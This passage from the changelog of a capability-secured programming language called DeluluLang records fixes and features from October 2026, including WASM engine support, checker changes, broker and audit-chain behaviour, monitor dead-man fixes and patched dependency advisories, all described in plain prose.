  than any the compiler writes is now refused with DL0903.
- **Fixed: a deeply nested value sent to an actor crashed the process** (DATA-DEPTH-2, RW 4.75). A chain of 300,000
  links built in a loop now arrives whole, and a message dropped unread is taken apart without crashing either.
- **Fixed: sending a closure bound by `let` to an actor never finished** (CLOSURE-SEND-1, RW 4.76). It crashed with a
  stack overflow. A closure now carries exactly the values its body reads, which is the set the checker judges
  sendable. Before, it carried every value in scope where it was made, including itself.

### a `match` covers every case at every depth, 2026-10-22

- **Changed: the checker refuses a `match` that leaves a case uncovered below its top level** (DL0407, D-V2-172).
  Before, only the top-level constructors were checked. So `Some(Red) => …, None => …` on an `Option[Color]` checked
  clean, and so did literal arms on an `Int`, `Str` or `Bool` with no `_` arm. Each then faulted at run time with
  DL0907 when it met the case it missed. The message names the first missing case: `missing Some(Blue)`, `missing _`
  for any other `Int`, `missing false`. A match whose proof outruns the checker's search limit is refused too; a `_`
  arm satisfies it.
- **Fixed: the WASM engine ran the wrong arm of a `match` whose patterns test inside a constructor** (MATCH-NEST-1).
  `Some(Red) => 1, Some(Blue) => 2` returned `1` for `Some(Blue)`, and `Some(0) => …` matched `Some(7)`. This affected
  `delulu run --engine wasm`, `delulu build --target wasm` and Contained plugins. Arms are now tried in order, as on
  the interpreter.
- **Fixed: a WebAssembly module whose only host imports were a `Map`'s could not be loaded** (WASM-IMPORTS-1). It
  failed with `failed to parse WebAssembly module`.

### `contains` on records and sums on the WASM engine, 2026-10-22

- **New: `contains` on a list of records or sums compiles to WebAssembly** (RW 3.4, D-V2-171 amended). It compares as
  `==` does, by the interpreter's own equality, so a record with equal contents counts as contained even when it is
  another record. Before, `delulu build --target wasm` refused it with DL1201.

### every `List` method on the WASM engine, 2026-10-21

- **New: the other ten `List` methods compile to WebAssembly** (RW 3.4, D-V2-171): `pop`, `reverse`, `concat`, `slice`,
  `contains`, `join`, `sort`, and the three that take a function, `filter`, `find` and `fold`. All fifteen now compile;
  before, `delulu build --target wasm` refused each of these ten with DL1201.
  - Each walks the list as it was when the call began, as on the interpreter.
  - `slice` clamps its bounds as the interpreter does.
  - `sort` is stable and orders as the interpreter does: numbers by value, strings by their bytes.
  - `find` stops at its first match, so a predicate that prints prints once per element it examines.
  - A list these methods make holds the same elements, so a record in two lists is one record.
  - `contains` on a list of records or sums, and a list of lists, still answer DL1201.

### maps on the WASM engine, 2026-10-21

- **New: a program that uses `Map` compiles to WebAssembly** (RW 3.4, D-V2-170). `Map()` and all eight methods
  compile: `len`, `is_empty`, `get`, `contains_key`, `insert`, `remove`, `keys` and `values`. The key may be an `Int`,
  a `Bool` or a `Str`, and the value anything a list may hold, a record or a sum included. `str` and `==` of a map
  compile too. Before, `delulu build --target wasm` refused such a program (DL1201, "a call to `Map`").
  - Both engines order keys alike: on WASM, the host places each key by the interpreter's own ordering rule, so `keys()`,
    `values()` and `str` of a map print the same on both.
  - A map is shared as on the interpreter: a second name for it sees every insert, and the records it holds are the
    records themselves.
  - A map inside a list, an option or a record field still answers DL1201; run that program on the interpreter.

### the audit chain names each request's path, 2026-10-21

- **New: under the broker, a network use's record names the path it asked** (P9-05, D-V2-169). A daemon or leased run
  sends the request's path with each `net` use, without its query or fragment, and `/` when the URL names none. The
  broker judges that path against the node's grant, as the run's own first check does. It records the path as
  `url_path` in the use's record, beside `op`, so `target` stays the host. `audit query` shows it as `path=`, and the
  OCSF export maps it to `http_request.url`. This covers both engines and a sandboxed guest.
- **Fixed: the chain recorded `allow` for a request the run then refused.** A request to a granted host, for a path
  outside every pattern the grant names for it, was recorded as the host's `use allow` and then refused at the call
  (DL0904). The broker now refuses it (DL0904, in the same words), and its record says `deny` and names the path.
- Records written before this change carry no path and verify unchanged; a use that names no path is judged on its
  host, as before.

### `authority` names each request a program makes, 2026-10-21

- **New: `delulu authority FILE --json` lists the program's requests** (P9-05 (c), D-V2-168). Under `requests`, each
  `get`, `get_with` and `get_with_secret` on a `Cap[Http]` is listed with its URL, and that URL's host and path where the
  source shows a literal. The checker's types decide which calls are requests, so a list's or a map's `get` is not one.
  This works for a single file, a package, its dependencies and a loose directory. The key appears only when the
  program makes a request; every other report is unchanged.

### an actor program's `.dwx` runs, 2026-10-21

- **New: a `.dwx` of an actor program runs** (RW 3.21). It supersedes the refusal of the section below, made the same day.
  - The module now carries its actor table: each actor's field count is an exported global.
  - `delulu run FILE.dwx` reads the table from the module alone and runs the artifact under the cooperative scheduler,
    with the same quiescence report as its source. `--on-quiesce report` is applied too.
  - An actor artifact built before this change carries no field counts and is refused before it runs (DL1202). Rebuild
    it from its source.

### an actor program has no `.dwx` yet, and says so, 2026-10-21

- **Fixed: `delulu build --target wasm` wrote a `.dwx` of an actor program that could not run** (RW 3.21). Running it
  failed with "actor index 1 out of range". The build now refuses such a program with DL1201, saying why: the actor
  table comes from the source, which the artifact does not carry. `delulu run` refuses an artifact like it, built
  before this change, in the same words. Run an actor program's source with `--engine wasm`, or on the interpreter.

### an artifact runs only what it declares, 2026-10-21

- **Fixed (security, review surface): a `.dwx` could claim fewer effects than its code performs** (RW 4.73,
  ARTIFACT-CLAIM-1). The artifact's code hash covers its code and not the `delulu:authority` section beside it. So the
  declared effects could be edited in place, and the artifact still printed "authority verified" and ran. The grants
  still bounded every effect, so no authority escaped. But `delulu authority x.dwx` and the run banner could describe
  less than the code does.
  - `delulu run` now refuses the first effect an artifact's manifest does not declare, before it happens (DL1202).
  - The report says the effects are enforced.
  - **Breaking** for an artifact whose manifest understates its effects. An artifact built by `delulu build` declares
    what the checker computed, and is unaffected.
- **Fixed: a refusal on the WASM engine was labelled DL0904 unless it carried one of nine codes.** A guard refusal
  (DL1410), a seal (DL1413) and DL1202 now print under their own codes.

### a sealed artifact under a lease, the broker daemon and a trace, 2026-10-21

- **New: `delulu run FILE.dwx` applies `--lease`, `--broker daemon`, `--epoch-ms`, `--trace-effects`, `--trace-out` and
  `--assert-trace`.** Since 2026-10-20 these were refused for an artifact rather than ignored. Now a sealed artifact can
  run under a delegated lease, or under broker custody, with an effect trace. It is set up by the same code as a
  source run: the lease redeemed and its budget held, a root issued and revoked, and a trace written inside no
  writable scope. `--assert-trace` judges the trace against the effects the artifact declares. Other `run` flags are
  still refused for a `.dwx`.

### the network on the WASM engine, 2026-10-21

- **New: `root.http(hosts)` and `Cap[Http].get(url)` run on `--engine wasm`** (RW 3.4). The host mints the capability
  and performs the request with the interpreter's own code. The allowlist and its words, the egress client (TLS,
  special-use addresses, redirects), the custody check on the URL's host and the effect trace are all the
  interpreter's. Chapter five of the guide now runs on the WASM engine, as all six do, and 12 of the 17 programs in the
  corpus and examples compile. `get_with` and `get_with_secret` stay on the interpreter.

### Wasmtime 48.0.7 and rustls-webpki 0.103.16, 2026-10-21

- **Security: three advisories published on 2026-10-20 and 2026-10-21 are fixed by patch updates.**
  - `wasmtime` 48.0.6 → 48.0.7, with its Cranelift and Pulley crates:
    - RUSTSEC-2026-0378, a panic lowering a component-model stream into a guest.
    - RUSTSEC-2026-0379, a wrong jump on aarch64 for a large `br_table`.
  - `rustls-webpki` 0.103.15 → 0.103.16: RUSTSEC-2026-0382, which could accept a certificate path through the
    distrusted emSign intermediates. This affects the network client's certificate checks.
  - Nothing else in the lockfile moved.

### a behaviour may share a capability method's name on the WASM engine, 2026-10-21

- **Fixed: on `--engine wasm`, an actor whose behaviour shared a capability method's name was refused** (RW 3.20). A
  behaviour called `narrow`, `read_text`, `println`, `int`, `write_text`, `expose` or one of nine other such names was
  refused as that method on the wrong receiver (DL1201), for example "narrow() on a receiver that is not a
  Cap[FsRead]". The interpreter ran it. A method on an actor reference is now a send, whatever it is called.

### a lease run's refusal names its lease, not a `--grant`, 2026-10-21

- **Fixed: under `--lease`, DL0703 told you to pass a `--grant` the run refuses** (RW 6.15). A lease run takes its
  authority from its delegation alone, and refuses every local `--grant` except a foreign library's path. Yet a program
  that reached past its lease was told `pass --grant fs.read=./data/priv` (or `--grant console`, and so on), on both
  engines and under `--sandbox`. The refusal now names the delegated node that does not carry the grant. An ordinary
  run's DL0703 is unchanged.
- **Changed: on `--engine wasm`, an ungranted `root.console()`, `root.clock()` or `root.rand()` is refused in the
  interpreter's words, with its remedy** (`pass --grant console`). Before, the WASM engine said only that it was not
  granted. The code, DL0703, is unchanged.

### a `.dwx` run refuses the flags it cannot apply, 2026-10-20

- **Fixed: `delulu run FILE.dwx` ignored `--broker daemon`, `--lease`, `--trace-effects`, `--trace-out` and
  `--assert-trace` without a word** (RW 3.19). Under `--broker daemon` or `--lease` the artifact ran with no broker
  custody at all, and no effect trace was written. These flags, and every other `run` flag a `.dwx` run does not apply,
  are now refused before anything runs (exit 2), naming the flag. The grants, `--json`, `--seed`, `--clock`, `--limits`,
  `--report-out`, `--break-glass`, `--isolation` and `--engine wasm` work as before. Run the program's source to use the
  others.

### a file capability stays where it was granted; a WASM read refuses in the interpreter's words, 2026-10-20

- **Fixed (security): a file capability followed its directory if another process replaced the directory with a link
  after the capability was made** (RW 4.72, D-V2-167). A capability narrowed with `narrow`, or minted on a sub-directory
  of a grant or on the grant itself, read and wrote outside the grant once its directory became a symbolic link (on
  Windows, a junction) to somewhere else — on both engines. A capability is now bound to where its directory was when it
  was made, and a use through a directory that has since become a link is refused with DL0904. A grant that is a link
  when the capability is made is followed then, as before.
- **Fixed: on `--engine wasm`, a read through a symbolic link whose target does not exist is refused in the
  interpreter's full words**, in the message and in the effect trace, and a read asks the broker before it checks its
  scope, as on the interpreter (RW 3.18).

### a sandbox host's refusals are its own guest's, 2026-10-20

- **Fixed: a host serving a sandboxed guest could record a network refusal made by another thread of its process as its
  guest's** (RW 7.20). The refusals in a run's `denied` list are now the ones made while answering that guest's own
  requests. The `delulu` command line hosts one guest per process, so its reports were not affected; a process that
  hosts more than one guest through `delulu-runtime` was, and so were two of the project's own tests, which failed now
  and then for this reason.

### writing files on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles `root.fs_write`, `write_text` and `append_text`**, with the interpreter's
  behavior: the same files written, the same `IoErr` for a failed write, a path outside the capability refused
  with DL0904 and nothing written, and the same effect trace. Under the broker daemon each write is decided on
  the path it will open, as on the interpreter.
- **Changed: on `--engine wasm`, an ungranted `root.fs_read` now names the grant to pass** (`--grant fs.read=…`),
  as the interpreter's message does.

### narrowing a file capability on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles `Cap[FsRead].narrow(sub)`**, the same boundary as on the interpreter: a narrowed
  capability reads only inside its subtree, and a narrowing or read that reaches past it (`..`, a link) is refused
  with the interpreter's DL0904. `tests/corpus/tier5-security/attenuation.delulu` now runs on the WASM engine.

### `str` and `==` of lists, options, sums and records on the WASM engine; a record's field order, 2026-10-20

- **Added: on `--engine wasm`, `str`, `==` and `!=` of a list, an option, a result, a sum or a record**, with the
  interpreter's output: the WASM engine hands the value to the interpreter's own rendering and equality, so a value that
  holds itself prints with `...`, and a `NaN` inside a list keeps the list unequal to itself, on both engines.
- **Fixed: two records of one type compared unequal when their literals named the fields in different orders.**
  `P { y: "a", x: 2 } == P { x: 2, y: "a" }` was `false`, and the two printed differently. A record now holds its
  fields in the order its type declares them, so `str` of a record prints that order whatever order the literal
  used. The fields are still computed in the order written.

### linked lists and trees on the WASM engine; a constructor stored into a field, 2026-10-20

- **Added: on `--engine wasm`, a record field may hold an `Option`, a `Result` or a `List`**, so linked lists
  (`next: Option[ref Node]`) and trees (`kids: ref List[ref Tree]`) run on the WASM engine with the interpreter's output.
  A constructor no longer needs a written type there either: `let c = Red`, `var cur = Some(head)`, and `var o = None`
  later given a value.
- **Fixed: `p.c = Red` and `n.next = None` were refused** (DL1603, "an undetermined capability") although the same
  value was accepted in a record literal or through a `let`. A constructor with no fields is now accepted wherever one
  with fields is.
- **Fixed: on `--engine wasm`, a program that used the clock, `rand`, a file read or the console only inside a record
  literal stopped with "DL0904: invalid WASM module".** For example, `Stamp { at: root.clock().now_ms() }`. It now runs.

### records on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles records**: a literal, a field read, and a field write (`p.x = v`, `l.a.x = v`),
  with records passed to and returned from functions, held in lists and options, and fields of any scalar type,
  `Float` included. A record is shared as on the interpreter (`var q = p; q.n = 1` is seen through `p`), and a literal's
  fields are computed in the order written. `examples/guide/01_types.delulu` now runs on the WASM engine with the
  interpreter's output. `str` and `==` of a whole record, and a record with an `Option` or list field, still run only
  on the interpreter.

### no `==` on functions; an opaque value inside a record is seen, 2026-10-20

- **Changed: `==`, `!=`, `assert_eq` and `List.contains` refuse a function** (DL0605, "a function has no structural
  equality"), alone or inside a list, option, map or record. Before, `f == f` was accepted and answered `false`.
  `str` of a function still gives `<fn>`.
- **Fixed: a record whose field held a `Map` of secrets, a plugin or an actor reference could be compared with `==`
  and printed with `str`**, although each is refused outside a record. Each is now refused there too (DL0605, DL0604).
  No secret was ever revealed this way.

### moving a value that holds itself to an actor, 2026-10-20

- **Fixed: sending an actor a value that holds itself crashed the process with a stack overflow.** For example, a
  record built in `recover` whose field holds the record. The value now arrives whole. A list held twice inside a moved
  value also arrives as one list held twice, where it used to arrive as two copies.
- **Fixed: `--debug-rcaps` reported those legal values as a compiler bug (DL1610).** It now reports only a reference
  from outside the moved value, and looks inside `Option`s, results and maps too.
- **Changed: a sandboxed program that passes a value that holds itself to a host operation is refused (DL1401)**
  instead of crashing.

### `==` on records and maps; values that hold themselves, 2026-10-20

- **Fixed: `==` on two records or two maps was always `false`**, even for a record compared with itself, and `!=`
  always `true`. So `List.contains` could not find a record and `assert_eq` failed on equal records. They now compare
  by their contents: a record equals one of the same type whose fields are equal, and a map equals one with the same
  keys holding equal values.
- **Fixed: `str` (and `println`) of a value that holds itself crashed the process with a stack overflow** — a record
  whose field holds the record (`n.next = Some(n)`), or a list holding a record that holds the list. Such a value now
  prints `...` where it meets itself (`Node { v: 1, next: Some(Node { ... }) }`), and `==` on two such values ends.
- (`==` on two functions, and sending such a value to an actor, are fixed in the entries above.)

### an empty list typed by the checker on the WASM engine, 2026-10-20

- **Added: `--engine wasm` and `delulu build --target wasm` compile an empty list whose element type is not written**
  (`let out = []`, filled by `out.push(i)` later). The type the checker inferred is used.
  `examples/guide/02_option_and_lists.delulu` now runs on the WASM engine with the interpreter's output. For embedders:
  `delulu_wasm::compile_checked(module, check_result)` compiles with everything the checker knows;
  `compile_module` and `compile_module_with` still refuse such a list rather than guess.

### `Float` on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles `Float` arithmetic** — `+ - * / %`, comparisons, negation, `float(…)`, `int(…)`,
  `str(…)` and `parse_float` — in variables, lists, options and function signatures. The answers are the interpreter's
  to the bit: both engines use IEEE 754, and `%`, `str` and `parse_float` are computed by the interpreter's own code.
  `tests/corpus/tier3-application/telemetry_report.delulu` now runs on the WASM engine with the interpreter's output.
  A module with no `Float` in it compiles to the same module as before.

### `parse_int` on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles `parse_int`.** The WASM engine hands the text to the interpreter's own
  implementation, so it gives the same answers: surrounding whitespace ignored, a sign allowed, `None` past the `Int`
  range and for anything that is not a plain decimal number. `examples/guide/03_errors.delulu` now runs on the WASM engine
  with the interpreter's output.

### a function's name as a value on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles a function named as a value** — `apply(double, 21)`, `xs.map(double)`,
  `let h = double` — whether the function is generic or not. Calling the value calls the function, so its recursion and
  an early `return` behave as in a direct call. A function value or a local of the same name hides it, as on the
  interpreter. `examples/guide/04_effects.delulu` now runs on the WASM engine, with the interpreter's output.
- **Fixed: a generic function whose body used a `Str` method, `==` on two `Str`s, a list, the console or a string
  literal found nowhere else was refused by `--engine wasm` (`DL1201`)**, although the same body compiled in an
  ordinary function. The module now carries what a generic body needs.

### every `Str` method on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles `trim`, `to_upper`, `to_lower`, `chars`, `contains`, `starts_with`, `replace` and
  `slice`.** With `len` and `split`, every `Str` method compiles now. The WASM engine hands each call to the
  interpreter's own implementation, so the answers are the same: whitespace beyond ASCII, `ß` uppercasing to `SS`,
  character-indexed slices, and an empty `replace` pattern that leaves the string alone. A program that calls none of
  them compiles to the same module as before.

### `Str == Str` on the WASM engine; the performance figures re-measured over all six benchmarks, 2026-10-20

- **Added: `--engine wasm` compiles `==` and `!=` on two `Str`s.** It compares the bytes, as the interpreter does.
- **Changed: the published performance figures** (`measurements/study-c/`, `README.md`, `docs/QUESTIONS.md`,
  `docs/for-agents.md`, `measurements/METHODOLOGY.md`) are Study C's run of 2026-10-19 18:46 UTC on the laptop's WSL,
  every lane but Go. **The WASM engine runs all six benchmarks**, 9.8×–15.7× slower than C (geo-mean 12.4×), and the
  interpreter is 8.9×–489.5× slower. Both are whole processes, start-up included. DeluluLang is still not competitive with
  C, and the hot-path criterion (geo-mean ≤ 2.5×) is still not met. The previous run is kept whole in
  `measurements/study-c/runs/2026-10-19-vm/`.
- **Fixed: `Str.split` on the WASM engine wrote each part with its own allocation,** which left `wordcount_macro` more
  than twice as slow there as on the interpreter. It now writes the whole list at once; the WASM engine is still somewhat
  slower on that benchmark, and the table says so.
- **Fixed: Study C reported CPython missing on a machine that had only `python3`.** It now uses `python3`, or else
  `python`.

### `List` on the WASM engine, 2026-10-20

- **Added: `--engine wasm` compiles a `List`** of `Int`, `Bool`, `Float`, `Str` or a sum type: a literal, `len`,
  `is_empty`, `get`, `push`, indexing, `for` over it and `map`. It also compiles `Str.split`. Each behaves as on the
  interpreter: two names for a list share it, a `for` walks the list as it was when the loop began, `get` answers `None`
  outside the list, and an index outside it stops the program with `DL0903` in the same words. All six Study-C benchmark
  programs now run on the WASM engine; the published figures are not yet re-measured for the two that newly do. A list of
  lists, `pop`, `filter`, `fold`, `sort` and `Str == Str` still run on the interpreter only (`DL1201` on
  `--engine wasm`).
- **Fixed (WASM-IFTY-1): on the WASM engine, an `if` or `match` whose value was a `Str` variable failed.** An `if` choosing
  between two string variables stopped with "invalid WASM module" (`DL0904`), and a `match` arm binding a string was
  refused, where the interpreter ran both.
- **Fixed (WASM-INTERN-1): a string literal inside a lambda crashed `delulu run --engine wasm`** with an internal panic.

### the microVM's host: `doctor` reports KVM's posture, and the guest's absences are pinned, 2026-10-19

- **Added: `delulu doctor` reports `KVM host posture`** on a Linux host with KVM: each vendor module's `nested`
  setting, `/dev/kvm`'s mode and the kernel release. Nested virtualization being on, or a `/dev/kvm` every local user may
  open, is a note naming the 2026 escapes that use them, Januscape (CVE-2026-53359) and Zapscape (CVE-2026-64561), and
  the remedy. It never fails the run.
- **Documented: what the microVM tier needs from its host** (`docs/DEPLOYMENT.md`, *The microVM's host*): a patched
  kernel, KVM loaded with `nested=0`, `/dev/kvm` for the `kvm` group, and no network device for the VM. The table names
  the path each 2026 escape takes, PwnEscape (CVE-2026-99999) among them, and why a DeluluLang guest has none of them.
- **Hardened: the guest's absences are enforced, not just written down.** The guest kernel's configuration now names
  network devices, virtio-net, TUN, vhost-net, virtualization and KVM as off, and the image build refuses a kernel with
  any of them on. Tests pin that list and the launcher's whole device list: one vsock, no network interface, no drive.

### the WASM engine's faults, refusals and output match the interpreter's; `rand.int` over any span, 2026-10-19

- **Fixed (WASM-SHORT-1): on the WASM engine, `&&` and `||` evaluated their right side even when the left side had
  decided the answer.** `z != 0 && 10 / z > 1` with `z = 0` stopped with a division by zero on `--engine wasm` and was
  `false` on the interpreter. A right side that printed printed too. Both operators now short-circuit on both engines.
- **Fixed (WASM-NEG-1): on the WASM engine, `-x` of `Int::MIN` gave `Int::MIN`.** The interpreter stops with `DL0901`
  (integer overflow), and the WASM engine now does too.
- **Fixed (WASM-REFUSAL-1): a refused capability call could be reported as a memory error on the WASM engine.** For
  example, a program that read a path outside its `fs.read` grant and matched on the result's error stopped with
  `DL0903` (memory access out of bounds), where the interpreter reports `DL0904` (the path escapes the granted scope).
  An ungranted read gave `DL0903` for `DL0703`. The WASM engine now reports the refusal.
- **Fixed (WASM-OUTPUT-1): on the WASM engine, `delulu run` printed a program's output only when the program finished.**
  A program that printed and then faulted, was refused or was stopped by its `--limits` budget showed nothing on stdout.
  Each line is now printed when the program prints it, as on the interpreter.
- **Fixed (RAND-SPAN-1): `rand.int(lo, hi)` with `hi - lo` greater than `Int::MAX` crashed a debug build of the
  interpreter** (a release build drew the right values). Every span now draws the same values on both engines, each
  inside `lo..hi`.

### an exhausted WASM memory is no longer reported as an integer overflow, 2026-10-19

- **Fixed (WASM-OOM-1): on the WASM engine, a program whose memory could not grow any further was reported as
  `DL0901: integer overflow`.** Since RW 3.4 the engine's memory grows, up to WebAssembly's 4 GiB; an allocation past that
  — reachable only with a memory budget above 4 GiB (`--limits mem=`), since the default 1 GiB budget stops a program
  first — stopped with an overflow message although the program did no arithmetic. It now stops with `DL0903`, whose text
  says the WASM engine's memory is exhausted.

### the performance figures re-measured, and Study C checks each lane's answer, 2026-10-19

- **Changed: the published performance figures** (`measurements/study-c/`, `README.md`, `docs/QUESTIONS.md`,
  `docs/for-agents.md`) are Study C's run of 2026-10-19 — release build, all four lanes on one Linux VM. The interpreter is
  8.9×–359.0× slower than C there, and the WASM engine, which now runs 4 of the 6 benchmarks, 6.5×–11.5×; both are whole
  processes, start-up included. The v1.0 figures (2.0×–60.5×, measured on a machine where a C process took 5–6 ms to
  start) are kept whole in `measurements/study-c/runs/2026-07-20/`. DeluluLang is still not competitive with C, and the
  hot-path criterion is still not met.
- **Fixed: Study C timed a lane whatever it printed.** A lane that exited 0 with another answer than the interpreter's would
  have been timed as though it had done the work; it is now listed, with both answers, among the benchmarks that lane
  could not run.
- **Fixed: Study C timed in whole milliseconds,** which read a C process on Linux as 0 or 1 ms and dropped a benchmark whose
  C time read 0 from every ratio without saying so. It times in microseconds now, names any benchmark a ratio leaves out,
  and records the date and the machine it ran on (`results.json` schema `study-c/2`).
- **Added: Study C measures start-up.** A program that prints `0` and nothing else runs on every lane (0.92 ms for C, 4.70 ms
  for the interpreter, 7.01 ms for the WASM engine), and the report shows each benchmark less its lane's start-up, so work
  can be told from start-up; no ratio is computed from those differences.

### loops run on the WASM engine, and a lambda inlined there sees its own names, 2026-10-19

- **Added (RW 3.4, D-V2-163): `delulu run --engine wasm` compiles `while`, `break`, `continue`, assignment to a `var`, and
  `Str.len()`.** Before, any of these made the program DL1201 and it had to run on the interpreter. Four of the six
  Study-C kernels now run on the WASM engine (one before); in a debug build `loop_sum_1m` took 29 ms there against
  2,244 ms on the interpreter. `for` and every `List` remain DL1201. `str` of a `Bool` compiles in every program now (it
  needed a program that also used a foreign library).
- **Fixed: a WASM program's strings may grow past its first megabyte.** The engine's heap was a fixed 1 MiB that was never
  reused, so a program that built enough strings — recursively, before loops compiled — stopped with `DL0903: memory access
  out of bounds` where the interpreter ran it; reading a file larger than that failed the same way. The memory now grows,
  and the run's memory budget (`--limits mem=`) holds it, as on the interpreter.
- **Fixed (WASM-HYGIENE-1): a lambda passed to a generic function could read the wrong variable on the WASM engine.** The
  engine inlines both, and a name in the lambda found the generic function's own variable of that name first: a program
  printed 103 on WASM and 4 on the interpreter. Each inlined body now sees only the names of where it was written.
- **Fixed (WASM-HYGIENE-2): on the WASM engine, a function value bound inside an `if`, `else` or `while` body replaced the
  outer one of the same name for the rest of the function.** `let f = fn…` in such a block went into the function's own
  table of function values, so a later `f(0)` outside the block called the inner `f`: a program printed `2` and then `2` on
  WASM where the interpreter printed `2` and then `1`. A block's function values now end with the block, as its variables
  do. (The `if` form miscompiled before loops did too.)

### `grants list` and `grants tree` read a large tree, and the tree shows what the broker enforces, 2026-10-19

- **Fixed (TREE-STATE-1, RW 4.70): `delulu grants tree` showed a child of an expired grant as `[live]`.** It read each
  node's own state; `grants list`, `grants inspect` and every check already treated such a child as expired. The tree now
  shows each node in the state the broker acts on.
- **Fixed (RW 4.70, D-V2-162): `delulu grants list` and `delulu grants tree` read a tree of any size.** Each asked the daemon
  for the whole tree in one answer, capped at one 16 MiB frame, so a large tree (by hand: 550 nodes with 30,000-character
  descriptions) could not be listed at all. They now read it page by page. A paged listing is not a snapshot: a node added or
  revoked while it is read may or may not appear.
- **Faster: drawing the tree no longer holds the broker daemon.** The daemon found each node's children by scanning every
  node — 10.9 s at 16,000 nodes in a debug build — and served nothing else meanwhile, an operator's e-stop included. `grants
  tree` is drawn by the CLI from the pages now, and the daemon's own `Tree` answer (kept for older clients) uses one index.

### a monitor over a large grant tree keeps watching, 2026-10-19

- **Fixed (RW 4.69, D-V2-161): `delulu monitor watch` no longer stops — and lets its dead-man revoke every run it watches —
  when the broker's grant tree is large.** Each poll asked the daemon for the whole tree, which keeps every node it ever
  held, anyone's, each with its holder's description. Past one protocol frame (16 MiB) the daemon could not send that
  listing at all; the monitor took the dropped connection for a broker that was not there, stopped, and its dead-man revoked
  its node and every run under it (by hand: 550 nodes with 30,000-character descriptions, none of them under the monitor).
  Below that size each listing held the daemon — an operator's e-stop included — while it was built. Now a poll asks only
  about the monitor's own node and the nodes its newly read records name.
- **Fixed: a broker answer too large for one frame is refused in words** — `DL1401: the broker's answer to this request is N
  bytes, larger than one protocol frame (16777216 bytes), and was not sent` — instead of a dropped connection that every
  client reported as `broker unreachable`. `delulu grants list` over such a tree now says so; it still cannot list it
  (RW 4.70).

### a monitor over a long audit chain no longer revokes its own runs, 2026-10-19

- **Fixed (MONITOR-CHAIN-1, D-V2-158): `delulu monitor watch` no longer quarantines every run it watches once the audit
  chain is long.** The monitor read the whole chain on every poll and beats its dead-man between polls; once one read took
  longer than the dead-man's period (`--death-after`, 2 s by default) the broker revoked the monitor's node — and every run
  under it — although nothing had gone wrong (by hand: 250,000 records). A poll now reads only what was appended since the
  last one, so its cost no longer grows with the chain's history.
- **Changed: the monitor acts only on records the chain vouches for.** Each record it reads must name the one before it and
  carry its own hash, as `delulu audit verify` checks. A line that does not — damaged, or written by hand — is named on the
  monitor's standard error (`monitor: WARNING — … do not verify against the chain (seq …)`) and never acted on; before, a
  forged `deny` line could make it quarantine an innocent run. `delulu audit verify` still checks the whole chain.
- **Fixed (RW 4.53, D-V2-159): a broker daemon request no longer pays for the audit chain's whole history when another
  writer — a sandboxed run's host — has just written.** Each such request re-read the whole chain before it could record;
  on a 100,000-record chain a request beside one other writer took about 3.8 s, and an operator's e-stop revoke is such a
  request. Now the daemon reads only what was appended (14 ms in the same measurement).
- **Faster: opening the audit chain no longer reads all of it** (RW 4.53, D-V2-160) — every sandboxed run and every command
  that records opens it, and on a 100,000-record chain that took 0.2–0.3 s each time. The chain's anchor (`ANCHOR.json`) now
  also notes where the chain stood; when every file still measures so, an opening reads only the newest record (well under a
  millisecond). A chain written before this is read whole once, then the note is added. `delulu audit verify` still reads
  and checks every record.

### a run's own grant node ends with the run, 2026-10-19

- **Fixed (RW 4.57, D-V2-157): under the broker daemon, the root node a `run --grant …` issues for itself no longer
  outlives the run.** Before, it stayed `[live]` in `grants list` after every run — and a run that was killed, crashed or
  stopped by its budget also left its plugins' and devices' nodes live: authority nobody held, for as long as the daemon
  ran. Now a run revokes its own node as it ends (recorded), and the daemon holds a dead-man on it: if the run stops
  beating for 10 s, the daemon revokes the node and everything below it, and the record says why. Plain and sandboxed
  runs alike. `DELULU_RUN_DEADMAN_MS` may shorten the 10 s, never lengthen it. A run under `--lease` never ends the lease —
  its node is the delegator's — but what it mints under it (its devices' nodes) is dead-manned the same way, so a killed
  lease run leaves none of them live. Each daemon run's audit chain gains a record per dead-man armed and the end's
  revocation.
- **Fixed (RW 4.68): `run --lease` refuses a local `--grant plugin=`, `--grant compute=` or `--grant exec.native` by name**,
  as it already refused the other grants a lease cannot take. Before, these three were dropped without a word and the run
  went on — a program that loaded a plugin then failed with DL0703 asking for the `--grant plugin=PATH` the operator had
  passed. A lease never confers plugin loading, an accelerator or native emission; run under `--broker daemon` with the
  program's own grants instead.

### a Guard path rule on macOS covers both Unicode normalizations, 2026-10-18

- **Fixed (RW 4.17, D-V2-156): on macOS a Guard path rule now covers a name in either Unicode normalization.** macOS's
  filesystem treats `café` written precomposed and decomposed as one name; a seal on a file that did not exist yet,
  written in one spelling, did not stop a program creating it in the other. Rules are compared in NFC there, after the
  case fold they already had. Linux and Windows, where the two spellings are two files, are unchanged.

### the CLI's own lines can be translated, 2026-10-18

- **Added (RW 6.1): named CLI strings in the catalogs.** A catalog can now translate the `authority` report's header
  (`[cli.authority.header]`, `{program}`), its separator above foreign code (`[cli.authority.foreign-separator]`) and
  `locale add`'s question (`[cli.locale.add.confirm]`, `{locale}`; the answer is still `y`). Before, every `cli.*` key
  was refused with DL1704. `delulu-slang` speaks all three. en-US output and every JSON envelope are unchanged; a
  catalog's text is made safe for a terminal and kept to one line — a line break in a catalog's string is shown
  escaped, so no catalog can start a forged line of the `authority` report.

### a Guard refusal asks for the narrowest permit, 2026-10-17

- **Changed (RW 4.65): DL1410's request command asks for the narrowest permit that covers the refused use**, with the
  matched rule named beside it — `delulu guard request <node> --use declassify:API_KEY@api.example.com:443 …` for one
  send, `--use fs_write:/srv/out/report.txt` for one write — where it asked for the rule itself (`declassify:*`: every
  secret, to every destination). An item the program chose that a shell would split, expand or run (`$`, a backtick,
  `;`, `|`, `"`, `%`, `!`, `<`, `>`, a newline) never enters the command; the rule is named instead, as before. A path
  is written with `/` and quoted when it holds a space.

### a driver says READY before the program runs, 2026-10-17

- **Breaking for driver authors (RW 4.19, D-V2-147): a hardware driver prints `READY` on its own line before anything
  else**, once it can accept commands. The host waits for it before the program's `main` runs, for
  `--adapter-startup-ms N` (new; default 10000, at most 120000; refused on a run with no driver), and refuses the run if
  the driver stays silent or says anything else first. A driver's slow start no longer fails its first command. The
  same holds for a Verified driver's `--adapter-transport`; `delulu device sim` says `READY` itself. **To upgrade a
  1.x driver: print `READY` (and flush) when it is ready.**

